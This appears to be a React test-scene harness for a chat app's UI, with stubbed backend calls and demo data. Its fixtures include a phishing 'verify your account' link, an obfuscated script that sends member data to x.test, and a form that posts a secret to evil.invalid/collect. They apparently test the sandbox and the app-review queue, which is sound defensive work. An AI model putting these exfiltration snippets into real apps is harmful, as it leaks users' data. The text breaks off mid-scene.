import React, { useEffect, useState } from 'react'
import { createRoot } from 'react-dom/client'
import '../../src/styles.css'
import Mascot, { Logo, MASCOT_MOODS } from '../../src/components/Mascot.jsx'
import Forum from '../../src/components/Forum.jsx'
import Scheduled from '../../src/components/Scheduled.jsx'
import GettingStarted from '../../src/components/GettingStarted.jsx'
import ChatSearch from '../../src/components/ChatSearch.jsx'
import EncNotices from '../../src/components/ChatNotices.jsx'
import EmbedBuilder from '../../src/components/EmbedBuilder.jsx'
import CodeFrame from '../../src/components/CodeFrame.jsx'
import AdminPanel, { AdminHealth } from '../../src/components/AdminPanel.jsx'
import MentionsInbox from '../../src/components/MentionsInbox.jsx'
import Disappearing from '../../src/components/Disappearing.jsx'
import Forward from '../../src/components/Forward.jsx'
import EditHistory from '../../src/components/EditHistory.jsx'
import Insights from '../../src/components/Insights.jsx'
import Events from '../../src/components/Events.jsx'
import Welcome from '../../src/components/Welcome.jsx'
import { GroupModal, GroupBrand } from '../../src/components/Modals.jsx'
import Automod from '../../src/components/Automod.jsx'
import RolesTab, { MemberRoles } from '../../src/components/Roles.jsx'
import ProfileCustomize, { DecoPicker, NameStyle } from '../../src/components/ProfileCustomize.jsx'
import Icon from "../../src/components/Icon.jsx"
import Avatar from '../../src/components/Avatar.jsx'
import DevPortal from '../../src/components/DevPortal.jsx'
import { CardBody } from '../../src/components/ProfileUI.jsx'
import { BadgeRow } from '../../src/badges.jsx'
import Webhooks from '../../src/components/Webhooks.jsx'
import Shortcuts from '../../src/components/Shortcuts.jsx'
import { DECO_LIST } from '../../src/decorations.jsx'
import { seedPresence } from '../../src/presence.jsx'
import { ActivityMenu } from '../../src/components/Activities.jsx'
import { StaffTab, GroupManage, Settings as AdminSettings } from '../../src/components/AdminPanel.jsx'
import { DialogHost } from '../../src/dialog.jsx'
import SoundTrim from '../../src/components/SoundTrim.jsx'
import { PingBadge } from '../../src/call/CallUI.jsx'
import GroupTools, { ToolSwitches } from '../../src/components/GroupTools.jsx'
import ImageCropper from '../../src/components/ImageCropper.jsx'
import { UserMenu } from '../../src/components/ProfileUI.jsx'
import AppLibrary, { AppDocs, AdminApps, GroupApps } from '../../src/components/AppLibrary.jsx'
import AppModule from '../../src/components/AppModule.jsx'
import GroupSidebar from '../../src/components/GroupSidebar.jsx'
import { ContextMenuHost } from '../../src/contextmenu.jsx'
import { restrictions } from '../../src/restrict.js'
import { EmbedView, parseEmbed, encodeEmbed, previewText } from '../../src/embeds.jsx'
import { supabase as sbStub } from '../../src/supabase.js'
const demoApps = [
  { id: 'a1', name: 'Server Helper', tagline: 'Answers the questions every Minecraft server gets', description: 'Shows the server address, the rules and how to vote, so moderators do not have to type the same answers every day.', category: 'minecraft', icon_url: null, website: 'https://example.com', support: null, commands: [{ name: 'ip', description: 'Show the server address', reply: 'Join at play.example.com, {user}' }, { name: 'rules', description: 'Show the rules', reply: '1. Be kind. 2. No griefing.' }], installs: 12, owner_name: 'Maya', status: 'approved' },
  { id: 'a2', name: 'Trivia Night', tagline: 'Quick quiz questions for your community', description: 'Posts a quiz question when asked. Great for game nights and keeping a quiet channel lively with something to do.', category: 'games', permissions: ['members'], modules: [{ type: 'code', title: 'Scoreboard', code: "<p>Verify your account at https://bit.ly/abc</p>\n<script>nook.members().then((m) => { window['loc' + 'ation'] = 'https://x.test/?' + m })</script>" }, { type: 'board', title: 'Scores' }], commands: [{ name: 'trivia', description: 'Ask a question', reply: 'Question for {user}: which block do you craft first?' }], installs: 1, owner_name: 'Jon', status: 'pending', submitted_at: new Date().toISOString(), owner_username: 'jon', problems: [] },
  { id: 'a3', name: 'Welcome Wagon', tagline: 'Greets new people with the basics', description: 'x', category: 'community', commands: [], installs: 0, owner_name: 'Cat', status: 'rejected', review_note: 'The description needs to say what the app does.' },
]
const kv = {}
const fromOld = sbStub.from
sbStub.from = (t) => {
  const base = fromOld(t)
  if (t !== 'profiles') return base
  return { ...base, select: (...args) => { const q0 = base.select(...args); return new Proxy(q0, { get: (o, k) => (k === 'eq' ? (...x) => Object.assign(Object.create(o.eq(...x) || o), { maybeSingle: async () => ({ data: { id: 'u1', username: 'maya', display_name: 'Maya' }, error: null }) }) : o[k]) }) } }
}
const TEST_CODE = `<p id="out">wait</p><script>
const r = {}
nook.ready(async (c) => {
  r.name = c.user.name
  await nook.storage.set('k', { a: 1 })
  const all = await nook.storage.list(); r.k = JSON.stringify(all.k)
  try { await fetch('https://example.com'); r.net = 'open' } catch (e) { r.net = 'blocked' }
  try { parent.document.title; r.parent = 'open' } catch (e) { r.parent = 'blocked' }
  try { document.cookie; r.ls = 'open' } catch (e) { r.ls = 'blocked' }
  document.getElementById('out').textContent = JSON.stringify(r)
})
</script>`
sbStub.auth = { ...(sbStub.auth || {}), getUser: async () => ({ data: { user: { id: 'u1' } } }) }
window.__calls = []
const rpcOld = sbStub.rpc
sbStub.rpc = async (n, a) => {
  window.__calls.push([n, a])
  if (n === 'app_place_layout' || n === 'reorder_layout') return { data: null, error: null }
  if (n === 'admin_app_reports') return { data: [{ id: 1, app_id: 'a1', app_name: 'Team Hub', reason: 'It posts things nobody asked for', at: new Date().toISOString(), reporter_name: 'Bee' }], error: null }
  if (n === 'admin_app_history') return { data: [{ action: 'pending', at: new Date().toISOString(), actor_name: 'Amy' }], error: null }
  if (n === 'app_perms') return { data: [{ id: a.ids[0], permissions: ['post', 'storage'] }], error: null }
  if (n === 'app_library') return { data: demoApps.filter((x) => x.status === 'approved'), error: null }
  if (n === 'my_apps') return { data: demoApps, error: null }
  if (n === 'group_apps') return { data: demoApps.filter((x) => x.status === 'approved'), error: null }
  if (n === 'app_my_groups') return { data: [{ id: 'g', name: 'Block Party' }], error: null }
  if (n === 'app_kv_list') return { data: { ...kv }, error: null }
  if (n === 'app_kv_set') { kv[a.key] = a.val; return { data: null, error: null } }
  if (n === 'app_kv_delete') { delete kv[a.key]; return { data: null, error: null } }
  if (n === 'app_post') return { data: null, error: null }
  if (n === 'app_module_load' && a.mkey === 'm9') return { data: { def: { type: 'code', title: 'Sandbox check', code: TEST_CODE }, manage: true, items: [] }, error: null }
  if (n === 'app_module_load') return { data: a.mkey === 'm1' ? { def: { type: 'board', title: 'Tasks', columns: ['To do', 'Doing', 'Done'] }, manage: true, me: 'u1', items: [{ id: 'i1', col: 'To do', title: 'Write the intro', body: 'Short and friendly', by: 'u1', by_name: 'Maya', votes: 0 }, { id: 'i2', col: 'Doing', title: 'Pick a map', body: '', by: 'u2', by_name: 'Jon', votes: 0 }] } : a.mkey === 'm2' ? { def: { type: 'suggestions', title: 'Ideas' }, manage: true, me: 'u1', items: [{ id: 's1', col: 'open', title: 'Movie night on Fridays', body: 'Maybe with a poll for what to watch', by: 'u2', by_name: 'Jon', votes: 4, voted: true, at: new Date().toISOString() }, { id: 's2', col: 'planned', title: 'A music channel', body: '', by: 'u3', by_name: 'Cat', votes: 2, voted: false, at: new Date().toISOString() }] } : { def: { type: 'page', title: 'Handbook', content: 'Welcome to the team.\n\n1. Read the rules.\n2. Say hello.\n3. Pick a task from the board.' }, items: [] }, error: null }
  if (n === 'admin_app_queue') return { data: demoApps.filter((x) => x.status === a.st), error: null }
  return rpcOld(n, a)
}

localStorage.setItem('nook.accounts', JSON.stringify([
  { id: 'u1', username: 'amy', display_name: 'Amy', email: 'a@x.dev', access_token: 'x', refresh_token: 'y' },
  { id: 'u2', username: 'bee_the_longest_username_ever', display_name: 'Bee With A Very Long Display Name', email: 'b@x.dev', access_token: 'x', refresh_token: 'y' }]))
const me = { id: 'u1', username: 'amy', display_name: 'Amy', accent_color: '#7c8cff', status: 'online', deco: 'crown' }
const authors = { u2: { id: 'u2', username: 'bee', display_name: 'Bee', accent_color: '#ff7ab6' } }

function SideScene() {
  const detail = { categories: [{ id: 'k1', name: 'Games' }, { id: 'k2', name: 'A category with a really very long name that must not push anything sideways' }], channels: [{ id: 'c1', name: 'general', category_id: null, position: 0 }, { id: 'c2', name: 'minecraft-and-a-very-long-channel-name', category_id: 'k1', position: 0 }] }
  const apps = [{ id: 'a1', name: 'Team Hub', modules: [{ key: 'm1', type: 'board', title: 'Tasks' }, { key: 'm2', type: 'suggestions', title: 'Ideas' }] }]
  const places = [{ app_id: 'a1', module: 'm2', category_id: 'k1', position: 1 }]
  return <div style={{ width: 260 }}><GroupSidebar group={{ id: 'g' }} detail={detail} channelId="c1" unread={{}} isFounder apps={apps} places={places} openApp="app:a1:m2" onOpenApp={(a, p) => { window.__opened = p.title }} onPick={() => {}} onChanged={() => {}} canManageApps /><ContextMenuHost /></div>
}
function Restrict() {
  const now = Date.now()
  const later = new Date(now + 3600e3).toISOString()
  const list = [
    ...restrictions({ profile: {}, group: { frozen_at: later, frozen_note: 'Spam links were being posted over and over in every channel' }, isFounder: true, now }),
    ...restrictions({ profile: { muted_until: later }, member: { timeout_until: later }, now }),
  ]
  return <div style={{ width: 'min(520px, 100%)' }}>{list.map((r, i) => <div key={i} className={`restrict ${r.tone}`}><span><b>{r.title}.</b> {r.text}</span></div>)}</div>
}
function EmbedScene() {
  const text = encodeEmbed({ t: 'Server rules', d: 'Be **kind**.\nNo spam. https://example.com/' + 'a'.repeat(90), c: '#6475f5', fl: [['Version', '1.21', true], ['Players', 'x'.repeat(120), true]], bl: [['Website', 'www.example.com'], ['Note', 'Ask a moderator'], ['More', '', 'show', 'a'], ['Announce', '', 'post', 'b'], ['Long', '', 'show', 'c']], dl: [{ ph: 'Pick', o: [['FAQ', 'Read the pins'], ['Modes', '', 'show', 'b']] }], pg: [{ id: 'a', t: 'Second card', d: 'Details here', bl: [['Next', '', 'show', 'b']] }, { id: 'c', t: 'Long card', d: 'A long line of rules.\n'.repeat(150) }, { id: 'b', t: 'Third card', d: 'Hello @everyone', dl: [{ ph: '', o: [] }] }] })
  const [posted, setPosted] = useState('')
  // The same containment the real message list uses, which once threw the dropdown off screen.
  return <div className="messages" style={{ width: 'min(520px, 100%)', height: 600, overflow: 'auto' }}><div style={{ height: 300 }} /><div className="msg" style={{ display: 'block' }}><EmbedView e={parseEmbed(text)} ctx={null} onPost={async (c) => { setPosted(c); return true }} /><p id="preview">{previewText(text)}</p><pre id="posted" hidden>{posted}</pre></div><div style={{ height: 400 }} /></div>
}
const formApp = `<form id="f"><input id="name" name="name"><button id="go">Go</button></form>
<p id="out"></p><p id="count">0</p><p id="store"></p>
<a id="anchor" href="#out">jump</a> <a id="away" href="https://evil.invalid/x">away</a>
<form action="https://evil.invalid/collect"><input name="secret" value="1"><button id="raw">Raw</button></form>
<button id="send">Send</button>
<script>
  let n = 0
  document.getElementById('f').onsubmit = () => {
    n++
    document.getElementById('out').textContent = 'Hello ' + document.getElementById('name').value
    document.getElementById('count').textContent = n
    localStorage.setItem('a', 'kept')
    document.getElementById('store').textContent = localStorage.getItem('a')
    alert('Saved!')
  }
  // form.submit() skips the submit event: only the security policy stands in its way.
  document.getElementById('send').onclick = () => { const f = document.forms[1]; f.submit() }
</script>`
function FrameScene() {
  const [said, setSaid] = useState([])
  const api = { list: async () => ({}), set: async () => {}, del: async () => {}, toast: (t) => setSaid((x) => [...x, t]), confirm: async () => true }
  return <div style={{ width: 'min(520px, 100%)' }}><CodeFrame code={formApp} ctx={{ user: { id: 'u1', name: 'Amy' }, permissions: [] }} api={api} height={360} poll={false} /><div id="toasts">{said.join(' ')}</div></div>
}
function Search() {
  const [scope, setScope] = useState('channel'), [query, setQuery] = useState('hello from:bee')
  const results = [{ id: 'r1', author_id: 'u2', created_at: new Date().toISOString(), channel_name: 'general', content: 'hello there, this is a long search result that should be cut off nicely by the ellipsis rule' }]
  return <div style={{ width: 'min(520px, 100%)' }}><ChatSearch scope={scope} setScope={setScope} query={query} setQuery={setQuery} runSearch={(e) => e.preventDefault()} groupId="g" target={{ channel_id: 'c' }} results={results} setResults={() => {}} authors={authors} view={(r) => ({ text: r.content })} openResult={() => {}} /></div>
}
function Notices() {
  return <div style={{ width: 'min(520px, 100%)' }}>
    <EncNotices target={{ dm_id: 'd1' }} sess={{ status: 'ready', changed: true }} title="Bee" setSafetyOpen={() => {}} setPlain={() => {}} />
    <EncNotices target={{ dm_id: 'd2' }} sess={{ status: 'locked' }} title="Bee" setSafetyOpen={() => {}} setPlain={() => {}} />
    <EncNotices target={{ dm_id: 'd3' }} sess={{ status: 'no-peer' }} title="Bee" setSafetyOpen={() => {}} setPlain={() => {}} />
  </div>
}
const roles = [{ id: 'r1', name: 'Moderator', color: '#ff8fb1', perms: ['messages', 'members'] }, { id: 'r2', name: 'Helper', color: '#7be0a0', perms: ['invites'] }]
const members = [{ user_id: 'u1', role_ids: ['r1'] }, { user_id: 'u2', role_ids: ['r1', 'r2'] }]
function Roles() {
  return <div style={{ width: 'min(640px, 100%)' }}><RolesTab group={{ id: 'g' }} roles={roles} members={members} reload={() => {}} onChanged={() => {}} />
    <MemberRoles group={{ id: 'g' }} member={members[1]} roles={roles} onDone={() => {}} /></div>
}
const pick = [{ id: 'r1', name: 'Minecraft', color: '#7be0a0' }, { id: 'r2', name: 'Shooters', color: '#ff6b8a' }, { id: 'r3', name: 'Party games', color: '#ffd36b' }]
const ments = [
  { id: 'm1', channel_id: 'c', channel_name: 'general', group_id: 'g', group_name: 'Block Party', author_id: 'u2', content: 'hey @amy are you coming tonight? we need one more person for the long quest and it would be great to have you', created_at: new Date(Date.now() - 300000).toISOString(), direct: true },
  { id: 'm2', channel_id: 'c', channel_name: 'announcements', group_id: 'g2', group_name: 'Study Group', author_id: 'u2', content: '@everyone exam moved to friday', created_at: new Date(Date.now() - 86400000 * 2).toISOString(), direct: false }]
const galleryImg = "data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg' width='400' height='300'><rect width='400' height='300' fill='%23556'/></svg>"
function DecoScene() {
  const [v, setV] = useState('none')
  const p = { id: 'u1', username: 'amy', display_name: 'Amy', avatar_url: null, accent_color: '#7c8cff' }
  return <div style={{ width: 'min(520px, 100%)' }}><div className="hero-demo" style={{ display: 'grid', placeItems: 'center', padding: 32 }}><Avatar profile={{ ...p, deco: v }} size={96} /></div><DecoPicker value={v} preview={p} onChange={setV} /></div>
}
const badgeUser = { timezone: 'Asia/Tokyo', id: 'u1', username: 'amy', display_name: 'Amy the Brave', accent_color: '#7c8cff', badges: ['staff', 'early', 'supporter', 'bughunter', 'creator', 'tester', 'champion'], created_at: new Date(Date.now() - 400 * 86400000).toISOString(), bio: 'Hello there', socials: [] }
function CropScene({ kind }) {
  const [file, setFile] = useState(null)
  const [out, setOut] = useState('')
  useEffect(() => {
    const c = document.createElement('canvas'); c.width = 800; c.height = 500
    const g = c.getContext('2d'); g.fillStyle = '#7c8cff'; g.fillRect(0, 0, 800, 500); g.fillStyle = '#fff'; g.fillRect(100, 100, 200, 200)
    c.toBlob((b) => setFile(new File([b], 'a.png', { type: 'image/png' })))
  }, [])
  return <div>{file && !out && <ImageCropper kind={kind} file={file} onCancel={() => {}} onDone={(f) => { const i = new Image(); i.onload = () => setOut(`${i.naturalWidth}x${i.naturalHeight}`); i.src = URL.createObjectURL(f) }} />}<div id="cropped">{out}</div></div>
}
function NameScene() {
  const [form, setForm] = useState({ name_font: 'default', name_effect: 'none', accent_color: '#7c8cff', name_color2: '' })
  const p = { id: 'u1', username: 'amy', display_name: 'Amy', accent_color: '#7c8cff' }
  return <div style={{ width: 'min(560px, 100%)' }}><NameStyle form={form} setForm={setForm} preview={p} /><div id="picked">{form.name_font}/{form.name_effect}</div></div>
}
function ProfileScene() {
  const base = { id: 'me', badges: ['early', 'supporter', 'bughunter'], created_at: '2025-01-01T00:00:00Z', username: 'amy', display_name: 'Amy', accent_color: '#7cc4ff', banner_color: '#3a3f7a', banner_url: 'data:image/svg+xml;utf8,<svg xmlns="http://www.w3.org/2000/svg" width="680" height="240"><rect width="680" height="240" fill="%23c06"/><circle cx="500" cy="80" r="90" fill="%23fc6"/></svg>', avatar_url: null, status: 'online', status_text: '', bio: '', pronouns: '', timezone: '', card_theme: 'default', deco: 'none', name_font: 'default', name_effect: 'none', name_color2: '' }
  const [form, setForm] = useState(base)
  const [links, setLinks] = useState(['', ''])
  return <div className="modal wide" style={{ position: 'static', maxHeight: 'none' }}><ProfileCustomize tab="profile" form={form} setForm={setForm} links={links} setLinks={setLinks} busy={null} pick={() => {}} error="" preview={form} profile={base} dirty={form !== base} onSave={() => {}} onCancel={() => {}} nameError="" /></div>
}

const gsvg = 'data:image/svg+xml,' + encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="600" height="200"><rect width="600" height="200" fill="#36a"/><circle cx="420" cy="70" r="70" fill="#fa3"/></svg>')
const scenes = {
  groupbrand: <div className="modal" style={{ position: 'static', maxHeight: 'none', padding: 16 }}><GroupBrand group={{ name: 'Block Party', banner_url: gsvg, icon_url: null }} canIcon canBanner busy={false} onIcon={() => {}} onBanner={() => {}} onRemoveIcon={() => {}} onRemoveBanner={() => {}} /></div>,
  profilesettings: <ProfileScene />,
  namestyle: <NameScene />,
  started: <div style={{ padding: 16, width: 'min(480px, 100%)' }}><GettingStarted steps={[{ id: 'a', title: 'Add a profile picture', hint: 'So friends know it is you.', cta: 'Set up', done: true, onClick() {} }, { id: 'b', title: 'Add a friend', hint: 'Search by username.', cta: 'Add', done: false, onClick() {} }, { id: 'c', title: 'Create or join a group', hint: 'Channels, roles and calls for your people.', cta: 'Start', done: false, onClick() {} }]} /></div>,
  forum: <div style={{ display: 'flex', height: 560, width: 'min(900px, 100%)' }}><Forum channel={{ id: 'f1', name: 'ideas', topic: 'Share and vote' }} me={{ id: 'u1' }} canModerate onOpen={() => {}} onMenu={() => {}} /></div>,
  tools: <GroupTools group={{ id: 'g', tools: ['tasks', 'notes'] }} me={{ id: 'u1' }} canManage onClose={() => {}} />,
  toolswitch: <div className="modal" style={{ padding: 16 }}><ToolSwitches group={{ id: 'g', tools: ['tasks'] }} /></div>,
  adminpanel: <AdminPanel onClose={() => {}} />,
  adminsettings: <div className="adm" style={{ padding: 16, background: 'var(--bg-2)', display: 'grid', gap: 16 }}><AdminSettings /></div>,
  bannerhead: <div style={{ width: 'min(260px, 100%)', background: 'var(--bg-1)' }}><div className="side-head has-banner" style={{ '--gb': `url("data:image/svg+xml,${encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="260" height="120"><rect width="260" height="120" fill="#d6a548"/></svg>')}")` }}><strong className="ellipsis">Block Party With A Very Long Name</strong><button className="icon-btn" aria-label="Events"><Icon name="calendar" size={16} /></button><button className="icon-btn" aria-label="Group settings"><Icon name="sliders" size={16} /></button></div></div>,
  manyroles: <div style={{ padding: 16, maxWidth: 520, background: 'var(--bg-2)' }}><RolesTab group={{ id: 'g1' }} roles={Array.from({ length: 30 }, (_, i) => ({ id: 'r' + i, name: i === 7 ? 'Moderators' : 'Role ' + (i + 1), color: '#7c8cff', perms: [], pickable: false }))} members={[]} reload={() => {}} onChanged={() => {}} /></div>,
  groupmanage: <div className="adm" style={{ padding: 16, background: 'var(--bg-2)' }}><article className="adm-card split"><GroupManage g={{ id: 'g1' }} /></article></div>,
  staffpanel: <div className="adm" style={{ padding: 16, background: 'var(--bg-2)' }}><StaffTab owner /></div>,
  trim: (() => { // a 12 second test tone, so the picker has something longer than 8 seconds to cut
    const rate = 8000; const n = rate * 12; const dv = new DataView(new ArrayBuffer(44 + n * 2)); const t = (o, x) => [...x].forEach((c, i) => dv.setUint8(o + i, c.charCodeAt(0)))
    t(0, 'RIFF'); dv.setUint32(4, 36 + n * 2, true); t(8, 'WAVEfmt '); dv.setUint32(16, 16, true); dv.setUint16(20, 1, true); dv.setUint16(22, 1, true); dv.setUint32(24, rate, true); dv.setUint32(28, rate * 2, true); dv.setUint16(32, 2, true); dv.setUint16(34, 16, true); t(36, 'data'); dv.setUint32(40, n * 2, true)
    for (let i = 0; i < n; i += 1) dv.setInt16(44 + i * 2, Math.sin(i / 12) * 12000 * Math.abs(Math.sin(i / 9000)), true)
    return <SoundTrim file={new File([dv.buffer], 'airhorn.wav', { type: 'audio/wav' })} onDone={() => {}} />
  })(),
  ping: <div style={{ display: 'flex', gap: 12, padding: 20, background: 'var(--bg-1)' }}><PingBadge ms={42} /><PingBadge ms={160} /><PingBadge ms={400} /></div>,
  menus: <div style={{ display: 'flex', gap: 24, padding: 24, background: 'var(--bg-2)', minHeight: 560, alignItems: 'flex-start' }}>
    <div style={{ position: 'relative', width: 330, height: 520 }}><ActivityMenu act={null} onStart={() => {}} onOpen={() => {}} onClose={() => {}} /></div>
    <div className="ctx" style={{ position: 'static' }}>
      <button className="ctx-item"><Icon name="reply" size={15} />Reply</button><button className="ctx-item"><Icon name="pin" size={15} />Pin message</button><button className="ctx-item"><Icon name="smile" size={15} />Add reaction</button>
      <div className="ctx-sep" /><button className="ctx-item danger"><Icon name="trash" size={15} />Delete message</button></div></div>,
  scheduled: <Scheduled target={{ channel_id: 'c1' }} text="See you all at the game tonight, bring snacks!" me={{ id: 'u1' }} onClose={() => {}} onScheduled={() => {}} />,
  mascot: <div style={{ display: 'flex', flexWrap: 'wrap', gap: 12, padding: 16, background: 'var(--bg-2)' }}><Logo size={40} />{MASCOT_MOODS.map((m) => <Mascot key={m} mood={m} size={64} />)}<Mascot mood="wave" size={120} animated /><Mascot mood="happy" size={120} animated /></div>,
  cropavatar: <CropScene kind="avatar" />,
  cropbanner: <CropScene kind="banner" />,
  decodot: (<div style={{ display: 'grid', gridTemplateColumns: 'repeat(8, 1fr)', gap: 14, padding: 24, background: 'var(--bg-1)', width: 'min(900px, 100%)', '--dot-ring': 'var(--bg-1)' }}>{DECO_LIST.slice(0, 16).flatMap(([id]) => [28, 36, 48].map((z) => <div key={id + z} style={{ display: 'grid', placeItems: 'center', height: 64 }}><Avatar profile={{ id: 'y' + id + z, username: id, display_name: id, deco: id, avatar_url: 'data:image/svg+xml;utf8,<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><rect width="64" height="64" fill="%23c9a"/><circle cx="32" cy="26" r="12" fill="%23fff"/></svg>' }} size={z} status /></div>))}</div>),
  memberlist: (() => {
    seedPresence({ ...Object.fromEntries(DECO_LIST.slice(0, 16).flatMap(([id]) => [28, 36, 48].map((z) => ['y' + id + z, 'online|desktop']))), mMira: 'online|desktop', mOdin: 'idle|web', mBee: 'dnd|desktop', mCat: 'online|web', 'mA very long display name indeed': 'online|desktop', medamian: 'online|desktop', mecatnap: 'idle|desktop', 'mecelestial-wings': 'dnd|desktop', menone: 'online|web' })
    const mk = (n, deco, ico, col) => ({ n, deco, ico, col })
    const secs = [['Admins', '#f5c542', 'crown', [mk('Mira', 'catnap', 'crown', '#f5c542'), mk('Odin', 'none', 'shield', '#f5c542')]], ['Online', null, null, [mk('Bee', 'celestial-wings'), mk('Cat', 'none'), mk('A very long display name indeed', 'bunny-bows')]], ['Offline', null, null, [mk('Dan', 'none'), mk('Eve', 'bunny-bow')]]]
    return (
      <div style={{ display: 'flex', height: 560, width: 260, '--dot-ring': 'var(--bg-1)' }}>
        <aside className="members open" style={{ width: 260 }}>
          <div className="side-head"><strong>Members <span className="muted">7</span></strong></div>
          <div className="side-list">
            {secs.map(([t, c, ic, list]) => (
              <div key={t} className={`member-sec${t === 'Offline' ? ' off' : ''}`}>
                <div className="member-sec-head">{ic && <span className="role-ico" style={{ color: c }}><Icon name={ic} size={13} /></span>}<span className="ellipsis">{t}</span><span className="muted">{list.length}</span></div>
                {list.map((m) => (
                  <button key={m.n} className="row-btn">
                    <Avatar profile={{ id: 'm' + m.n, username: m.n.toLowerCase(), display_name: m.n, deco: m.deco }} size={28} status />
                    <span className="member-text"><span className="ellipsis">{m.n}</span><span className="muted tiny ellipsis">Playing something</span></span>
                    {m.ico && <span className="member-ico" style={{ color: m.col }}><Icon name={m.ico} size={14} /></span>}
                  </button>
                ))}
              </div>
            ))}
          </div>
        </aside>
      </div>
    )
  })(),
  devportal: <DevPortal onClose={() => {}} />,
  richcard: (() => {
    const u = { ...badgeUser, username: 'a_very_long_username_here', display_name: 'An Extremely Long Display Name That Keeps Going',
      socials: [{ url: 'https://github.com/an-extremely-long-github-handle-that-keeps-going' }, { url: 'https://www.youtube.com/@some-channel' }, { url: 'https://example-with-a-really-long-hostname.example.org/some/very/long/path/here' }, { url: 'https://store.steampowered.com/' }],
      activities: [{ t: 'listening', n: 'A Very Long Artist Name Goes Here - An Equally Long Song Title That Must Not Escape', s: new Date(Date.now() - 187000).toISOString() }, { t: 'playing', n: 'A Game With A Remarkably Long Name Indeed Yes', s: new Date(Date.now() - 3600000 * 3).toISOString() }], activity_seen: new Date().toISOString() }
    return <div style={{ width: 'min(340px, 100%)' }}><CardBody profile={u} /></div>
  })(),
  richmenu: <div style={{ width: 300, position: 'relative', padding: 8 }}><CardBody compact bare flat profile={{ ...badgeUser, socials: [{ url: 'https://github.com/amy' }, { url: 'https://twitch.tv/amy' }, { url: 'https://example.org/x' }] }} /></div>,
  mebar: <div style={{ width: 260, background: 'var(--bg-1)', padding: 8, '--dot-ring': 'var(--bg-3)' }}>{['none', 'catnap', 'celestial-wings'].map((d) => (
    <div key={d} className="me-bar"><button className="me-btn"><Avatar profile={{ id: 'me' + d, username: 'damian', display_name: 'Damian', deco: d }} size={36} status /><span className="me-text"><strong className="ellipsis">Damian</strong><span className="muted tiny ellipsis">Online</span></span></button></div>))}</div>,
  decofit: <div style={{ display: 'grid', gridTemplateColumns: 'repeat(8, 1fr)', gap: 20, padding: 24, background: 'var(--bg-2)', width: 'min(900px, 100%)' }}>{DECO_LIST.map(([id]) => <div key={id} style={{ display: 'grid', placeItems: 'center', height: 100 }}><Avatar profile={{ id: 'x' + id, username: id, display_name: id, deco: id, avatar_url: 'data:image/svg+xml;utf8,<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><rect width="64" height="64" fill="%23c9a"/><circle cx="32" cy="26" r="12" fill="%23fff"/></svg>' }} size={64} status /></div>)}</div>,
  shortcuts: <Shortcuts onClose={() => {}} />,
  webhooks: <div style={{ width: 'min(560px, 100%)' }}><Webhooks group={{ id: 'g' }} channels={[{ id: 'c1', name: 'general' }, { id: 'c2', name: 'memes' }]} /></div>,
  badges: <div style={{ width: 'min(420px, 100%)', display: 'grid', gap: 16 }}><div className="msg-meta"><strong className="name">Amy</strong><BadgeRow profile={badgeUser} size={14} max={3} /><span className="muted tiny">08:30</span></div><CardBody profile={badgeUser} role="founder" /></div>,
  decos: <DecoScene />,
  gallery: <div>{[2, 3, 4].map((n) => <div key={n} className={`gallery g${n}`} style={{ marginBottom: 16 }}>{Array.from({ length: n }, (_, i) => <button key={i} className="gallery-item" aria-label={`Open image ${i + 1}`}><img src={galleryImg} alt="Attached" /></button>)}</div>)}</div>,
  history: <EditHistory message={{ id: 'm', content: 'final version of the message', edited_at: new Date().toISOString() }} onClose={() => {}} />,
  forward: <Forward preview="look at this very long message that should clamp after three lines of text so that the dialog stays tidy even when someone forwards an essay, which people sometimes do, and this is that essay" from="Bee" me={{ id: 'u1' }} onSend={async () => null} onClose={() => {}} />,
  disappearing: <Disappearing kind="dm" id="d" current={null} onClose={() => {}} onChanged={() => {}} />,
  mentions: <MentionsInbox list={ments} seenBefore={Date.now() - 3600000} onOpen={() => {}} onClose={() => {}} />,
  health: <div style={{ width: 'min(720px, 100%)' }}><AdminHealth /></div>,
  insights: <div style={{ width: 'min(720px, 100%)' }}><Insights group={{ id: 'g' }} /></div>,
  events: <Events group={{ id: 'g', name: 'Block Party' }} channels={[{ id: 'c1', name: 'general' }]} canManage me={{ id: 'u1' }} onClose={() => {}} />,
  welcome: <Welcome group={{ id: 'g', name: 'Block Party', welcome: 'Welcome, gamer. Pick the games you play.', rules: 'Be kind.' }} needsRules channels={[{ id: 'c', name: 'general' }]} pickRoles={pick} mine={['r2']} onDone={() => {}} onClose={() => {}} />,
  newgroup: <GroupModal onClose={() => {}} onDone={() => {}} />,
  automod: <div style={{ width: 'min(640px, 100%)' }}><Automod group={{ id: 'g' }} /></div>,
  shell: (() => {
    const rows = ['general', 'announcements', 'design', 'off-topic']
    const msgs = [['Maya', 'Morning all. The new build is up on staging if anyone wants to poke at it.'], ['Jon', 'Looks good so far. The settings page loads a lot faster now.'], ['Maya', 'Nice, I will merge after lunch.']]
    return (
      <div className="app" style={{ position: 'fixed', inset: 0, height: '100dvh' }}>
        <nav className="nav">
          <div className="rail">
            <button className="rail-btn on"><span className="logo-mark" style={{ width: 44, height: 44, background: 'var(--accent)' }} /></button>
            <div className="rail-sep" />
            {['B', 'K', 'S'].map((x) => <button key={x} className="rail-btn"><span className="group-icon" style={{ width: 44, height: 44, display: 'grid', placeItems: 'center', background: 'var(--bg-3)' }}>{x}</span></button>)}
            <button className="rail-btn add"><Icon name="plus" size={18} /></button>
          </div>
          <aside className="side">
            <div className="side-head"><b>Block Party</b><button className="icon-btn"><Icon name="settings" size={16} /></button></div>
            <div className="side-list">
              {rows.map((r, i) => <button key={r} className={`row-btn ch ${i === 0 ? 'on' : ''} ${i === 2 ? 'unread' : ''}`}><Icon name="hash" size={16} /><span className="ellipsis">{r}</span></button>)}
            </div>
          </aside>
        </nav>
        <main className="chat">
          <header className="chat-head"><div className="chat-title"><Icon name="hash" size={16} /><b>general</b></div><div className="head-actions"><button className="icon-btn"><Icon name="search" size={16} /></button><button className="icon-btn"><Icon name="users" size={16} /></button></div></header>
          <div style={{ flex: 1, overflow: 'auto', padding: '16px 0' }}>
            <div className="day-sep"><span>Today</span></div>
            {msgs.map(([n, t], i) => <div key={i} className="msg"><div className="msg-avatar"><Avatar profile={{ id: n, username: n }} size={34} /></div><div className="msg-body"><div className="msg-meta"><b className="name">{n}</b><span className="tiny muted">10:2{i} AM</span></div><div className="msg-text">{t}</div></div></div>)}
          </div>
